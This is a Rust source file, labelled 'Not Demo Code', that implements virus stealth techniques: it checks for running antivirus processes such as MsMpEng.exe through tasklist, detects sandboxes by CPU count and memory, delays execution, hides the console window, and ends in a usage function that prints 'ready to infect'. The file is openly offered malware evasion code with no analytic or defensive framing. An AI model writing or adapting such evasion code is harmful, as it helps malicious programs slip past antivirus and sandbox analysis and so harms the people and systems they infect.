// Simple Virus Stealth Example - Not Demo Code
// Basic example of virus stealth techniques

use std::process::Command;
use std::thread;
use std::time::Duration;

pub struct SimpleVirusStealth;

impl SimpleVirusStealth {
    pub fn new() -> Self {
        Self
    }

    // Simple: Check if antivirus is running
    pub fn check_antivirus(&self) -> bool {
        let av_processes = ["MsMpEng.exe", "ekrn.exe", "avp.exe"];

        for proc in av_processes {
            if self.is_process_running(proc) {
                return true;
            }
        }
        false
    }

    // Simple: Check if running in sandbox
    pub fn check_sandbox(&self) -> bool {
        // Check CPU count - sandboxes often have 1 CPU
        if num_cpus::get() <= 1 {
            return true;
        }

        // Check memory - sandboxes have limited RAM
        if let Ok(mem) = sys_info::mem_info() {
            if mem.total < 2 * 1024 * 1024 * 1024 { // Less than 2GB
                return true;
            }
        }

        false
    }

    // Simple: Delay execution
    pub fn delay(&self, seconds: u64) {
        thread::sleep(Duration::from_secs(seconds));
    }

    // Simple: Hide console window
    pub fn hide_console(&self) {
        #[cfg(windows)]
        {
            use windows::Win32::System::Console::*;
            let _ = FreeConsole();
        }
    }

    // Helper: Check if process is running
    fn is_process_running(&self, process_name: &str) -> bool {
        match Command::new("tasklist")
            .arg("/FI")
            .arg(format!("IMAGENAME eq {}", process_name))
            .arg("/NH")
            .output()
        {
            Ok(output) => {
                let output_str = String::from_utf8_lossy(&output.stdout);
                output_str.contains(process_name)
            }
            Err(_) => false,
        }
    }
}

// Simple usage example
pub fn simple_stealth_example() {
    let stealth = SimpleVirusStealth::new();

    // Check environment
    if stealth.check_antivirus() {
        println!("AV detected - exiting");
        return;
    }

    if stealth.check_sandbox() {
        println!("Sandbox detected - exiting");
        return;
    }

    // Apply basic stealth
    stealth.hide_console();
    stealth.delay(5); // Wait 5 seconds

    println!("Stealth applied - ready to infect");
}